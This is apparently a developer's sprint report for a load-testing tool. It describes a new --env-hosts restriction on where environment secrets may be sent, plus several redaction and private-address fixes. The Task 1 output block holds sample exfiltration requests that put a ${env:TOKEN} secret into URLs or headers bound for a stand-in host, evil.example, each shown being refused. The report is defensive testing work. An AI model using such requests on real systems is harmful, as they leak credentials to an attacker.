# Sprint 17 round 3: --env-hosts and security leftovers (s17/r3-envhosts)

Branch `s17/r3-envhosts`, cut from `sprint17` adfd6f9. Localhost only, ports 20900-20902 (serve, redirecting target on 127.0.0.1, second target on 127.0.0.2); binaries and scratch APPDATA/HOME in `C:\Users\Admin\dev\brench-research\s17-r3-envhosts-bin\` (deleted at the end). Every process stopped by PID.

## Commits

| Commit | What |
|---|---|
| 1e945b7 | feat(serve,mcp): `--env-hosts` limits where `${env:NAME}` values go (owner decision 2026-12-28) |
| 2afc7fe | fix(import): OpenAPI `servers` / `--base-url` login becomes `${env:URL_PASSWORD}` |
| 3c8e8a9 | fix(compare,mcp): comparison history and MCP report files written 0600 |
| 3770a8e | fix(cli,engine): targets quoted redacted in error messages |
| 2588dcd | fix(engine): NAT64 (`64:ff9b::/96`, `64:ff9b:1::/48`) and IPv4-compatible forms of private IPv4 are private |
| c21fed6 | fix(cli): run log redacts more request-item secrets |

## Task 1: --env-hosts

- New package `internal/hostlist`: parse/match. Entries: `host` (any port), `host:port`, `*.domain` (subdomains only, not the apex; port allowed), IPs (`::1`, `[::1]:8080`, IPv4-mapped normalised to IPv4). Case-insensitive, trailing dot ignored, non-ASCII names IDNA-converted (`golang.org/x/net/idna`; x/net moves from indirect to direct in go.mod, already in the binary via grpc). A URL with no port uses the scheme default (80 http/ws, 443 https/wss, 1080 socks5).
- `envexpand.CheckHosts(cfg, list, who)`: runs on the config as submitted, before any lookup (tests count `getenv` calls: 0). Checks `url` (gRPC host:port), every scenario step's url (all steps, since `{{.Prev}}`/extract can carry a filled value), `connection.proxy`, `connection.resolve`/`connectTo` destinations. Host or port built from `{{...}}` or `${env:...}` is refused; placeholders in userinfo/path/query/headers/body are fine. No host / unparsable -> refused.
- Wired in: `POST /api/tests`, `POST /api/find` (server `expandEnvRec`), `POST /api/grpc/methods` (target checked when headers use placeholders), MCP `run_benchmark` and `find_rate`. `compare` paths already refuse placeholders.
- Redirects: new `models.Limits.EnvHosts string` (comma list; a string keeps `Limits` comparable, `mcp.New` compares it). Serve/MCP set it only for runs that were filled. `newHTTPClient`'s `CheckRedirect` refuses a hop to an unlisted host: the request fails `redirect to HOST refused: the request carries ${env:NAME} values and that host is not in --env-hosts`. Proven necessary: with the check disabled, Go's client forwarded the custom `X-Token` header on 307 to 127.0.0.2 (`TestEnvHostsRedirects`: "an unlisted host got 2655 requests (X-Token "env-s3cret")").
- Flags: `brench serve --env-hosts LIST` (config.ApplyFlags; no env var, like `--expand-env`/`--env-allow`), `brench mcp --env-hosts LIST`. `--expand-env` without it, `--env-hosts` without `--expand-env`, a malformed entry: usage error, exit 2.
- Docs: import.md (entries, the guarantee, what it does not cover: the listed host itself, DNS of a listed name, `Host` header sent as written, configs without placeholders, the CLI), mcp.md, cli.md (serve + mcp tables), config.md, web-ui.md (`/api/tests`, `/api/find`, `/api/grpc/methods`), agents.md. Help, man pages, completions, site regenerated.

Real output (serve on 127.0.0.1:20900, `--env-hosts 127.0.0.1:20901`, TOKEN=tok-REAL-s3cret):

```
$ brench serve --port 20900 --expand-env --env-allow TOKEN
brench serve: --expand-env needs --env-hosts HOST[,HOST2]: list the hosts the values may be sent to, for example --env-hosts api.example.com,*.staging.example.com, so a caller cannot send them to a host of its choosing
exit 2
$ brench mcp --expand-env --env-allow TOKEN --env-hosts https://api.example.com
brench mcp: --env-hosts: "https://api.example.com": not a host (write a host, host:port or *.domain, for example api.example.com,*.example.com,127.0.0.1:8080)
exit 2
POST /api/tests {"url":"http://evil.example/?k=${env:TOKEN}"}
{"error":"${env:NAME} values are sent only to the hosts in brench serve --env-hosts; url goes to evil.example:80, which is not listed: the operator must add it, or send the config without placeholders"}
POST /api/tests {"url":"http://{{.Vars.h}}/", headers X-Token ${env:TOKEN}}
{"error":"url builds its host from a template or placeholder: with ${env:NAME} values the host must be written out, so it can be checked against brench serve --env-hosts"}
POST /api/tests scenario step 2 -> http://127.0.0.2:20902/{{.Prev.body}}
{"error":"... scenario.steps[1].url goes to 127.0.0.2:20902, which is not listed: ..."}
POST /api/grpc/methods {"target":"127.0.0.2:20902","headers":{"authorization":"Bearer ${env:TOKEN}"}}
{"error":"... target goes to 127.0.0.2:20902, which is not listed: ..."}
redirect run (127.0.0.1:20901 answers 307 -> 127.0.0.2:20902), X-Token and body filled:
requests 323 failed 323
errors {'network error: redirect to 127.0.0.2:20902 refused: the request carries ${env:NAME} values and that host is not in --env-hosts': 323}
B saw 0 requests; "s3cret" in runs.json / serve log: 0
same run with --env-hosts 127.0.0.1:20901,127.0.0.2:20902: requests 152 failed 0, B got X-Token='tok-REAL-s3cret' 152 times
MCP run_benchmark {"url":"https://evil.example/", Authorization ${env:TOKEN}}:
"run_benchmark: invalid arguments: ${env:NAME} values are sent only to the hosts in brench mcp --env-hosts; url goes to evil.example:443, which is not listed: ..."
MCP find_rate with connection.resolve api.example.com:443:198.51.100.9:
"find_rate: invalid arguments: ... connection.resolve[0] goes to 198.51.100.9:443, which is not listed: ..."
```

Tests: `internal/hostlist` (Parse, Allows, AllowsURL tables), `envexpand.TestCheckHosts` (33 cases), `server.TestEnvHostsRefusesUnlistedHosts` (9 paths, 0 env reads), `server.TestEnvHostsRedirects` (127.0.0.1 -> 127.0.0.2, listed vs unlisted), `mcp.TestEnvHostsRefusesUnlistedHosts` (0 env reads), `config.TestExpandEnvFlags`, `cli.TestExpandEnvNeedsEnvHosts` (serve + mcp exit 2). Existing expand-env tests now set `--env-hosts` (`expandOn` helper); `TestExpandedValuesNotEchoedInErrors`/`TestRefusalHidesFilledValues` use a listed host and a value with a bad escape (`%zz`) so the refusal still comes after filling (the old `http:///${env:TOKEN}` is now refused earlier by the host check, without a value).

## Task 2: leftovers from s17-r2-security

1. **Run-log request items** (c21fed6). Proven with `TestRedactArgs`: `brench POST ':8080/login?token=t1' private_key=PK access_key=AK 'creds:={"password":"pw"}'` kept all four in `runs.commands.json` (`token=abc`, `password=` were already redacted). Now the URL positional (shorthand without scheme) goes through `loadtest.RedactTarget`, `field:=` JSON is checked at any depth, and `privatekey`/`private_key`/`accesskey`/`access_key` (and `-` forms) are secret names (the shared `sensitiveQuery` rule, so also `?access_key=` in URLs in history/reports). Real run: `"args": ["POST", ":20901/x?token=redacted&page=2", "name=ada", "private_key=[redacted]", "creds:=[redacted]", ...]`. Non-secret fields (`name=ada`, `email=`) stay by design (`brench again`); dev-loop.md now says so.
2. **0644 files** (3c8e8a9): `internal/compare/store.go` (also removes a stale `.tmp` that would keep its old mode) and MCP `writeReport` now 0600. Proven with Linux test binaries under WSL Ubuntu: before `mode -rw-r--r--, want -rw-------` for both; after PASS. The tests skip on Windows.
3. **OpenAPI servers userinfo** (2afc7fe): `servers[0].url` `https://ann:pw@...` and `--base-url` with a login kept the password in the YAML; now `${env:URL_PASSWORD}` / `${env:URL_USERINFO}` and the variable is listed (`TestOpenAPIServerLoginBecomesPlaceholder`). openapi import has no `--show-secrets`, so it is always replaced. import.md table updated.
4. **Raw URL in parse errors** (3770a8e). Before: `brench: invalid URL "https://ann:pw-s3cret@exa mple.com/?token=tok-s3cret" ...`, also "has no host", WebSocket URL, gRPC target, "URL given twice", "has no scheme". After (real binary): `brench: invalid URL "https://redacted@exa mple.com/?token=redacted" (invalid character " " in host name): ...`, `brench: URL "redacted@example.com/?token=redacted" has no scheme; try https://redacted@example.com/?token=redacted`, `brench: URL given twice ("https://a.example/?token=redacted" and --url "https://b.example/?token=redacted")`. New `loadtest.RedactTarget` (RedactURL plus userinfo of a scheme-less target). `TestTargetErrorsHideSecrets`, `TestRedactTarget`.
5. **NAT64** (2588dcd): `isPrivateIP` now treats `64:ff9b::/96` and IPv4-compatible `::/96` as private when the embedded IPv4 is, and `64:ff9b:1::/48` (RFC 8215 local use) as private. Under `--allow-loopback` a translated 127.0.0.1 stays blocked. `TestNAT64EmbeddedPrivate` (fails on old code for 8 cases). Real: `brench run 'http://[64:ff9b::a00:1]:8080/'` -> `64:ff9b::a00:1 is a private or loopback address: ...`. faq.md range list updated. 6to4/Teredo not handled (they route via public relays).

## Behaviour changes (for CHANGELOG)

- `brench serve`/`brench mcp --expand-env` now require `--env-hosts`; existing setups with only `--env-allow` fail to start (exit 2) with a message saying what to add. Filled configs to other hosts get 400 / a tool error; redirects of filled runs to other hosts fail the request.
- Error messages quote targets redacted.
- Run log redacts the shorthand URL's secrets, nested JSON secrets, private/access key fields; URL query `access_key`/`private_key` redacted in history and reports too.
- OpenAPI import replaces a server login with `${env:URL_PASSWORD}`.
- Comparison history and MCP report files 0600 (new writes).
- NAT64 / IPv4-compatible forms of private addresses blocked without `--allow-private`.

## Integrator notes

- Touches outside the brief's usual area, kept minimal: `internal/models/models.go` (+`Limits.EnvHosts string`, not stored), `internal/loadtest/{transport,config,proto_config,urlescape,redact}.go`, `internal/cli/{flags,requestitems,cmd_gate,runlog,app,cmd_mcp}.go`, `internal/compare/store.go`, `internal/importer/openapi.go`, `go.mod`.
- Likely conflicts: `internal/cli/app.go` (serve help), `cmd_mcp.go`, `docs/guide/cli.md`, `import.md`, `mcp.md`, `web-ui.md`, man pages, completions, `site/`. Regenerate (`go run ./scripts/mangen`, `sitegen`) rather than hand-merge.
- `golangci-lint run` reports one issue that is already at adfd6f9: `internal/insights/insights.go:408 (*ctx).slotWord is unused` (not mine, not touched).
- Not done / for the owner: the guarantee trusts DNS of listed names (documented); the CLI (`brench run -f`) still fills from the whole environment with no host list (documented, by design). 6to4 (`2002::/16`) and Teredo are not classed private.

## Checks

`gofmt -l .` empty, `go vet ./...` ok, `golangci-lint run` only the pre-existing insights issue (also `GOOS=linux` for cli/loadtest: 0 issues), `sitegen -check`, `mangen -check`, `schemagen -check` ok. `go test ./... -count=1`: 37 packages ok, 1 timing failure on the loaded machine (`bench/brenchtest TestCompareHandlers`: "a 50ms slower handler passed ... p = 0.20", other workstreams' runs in parallel); rerun alone: ok.
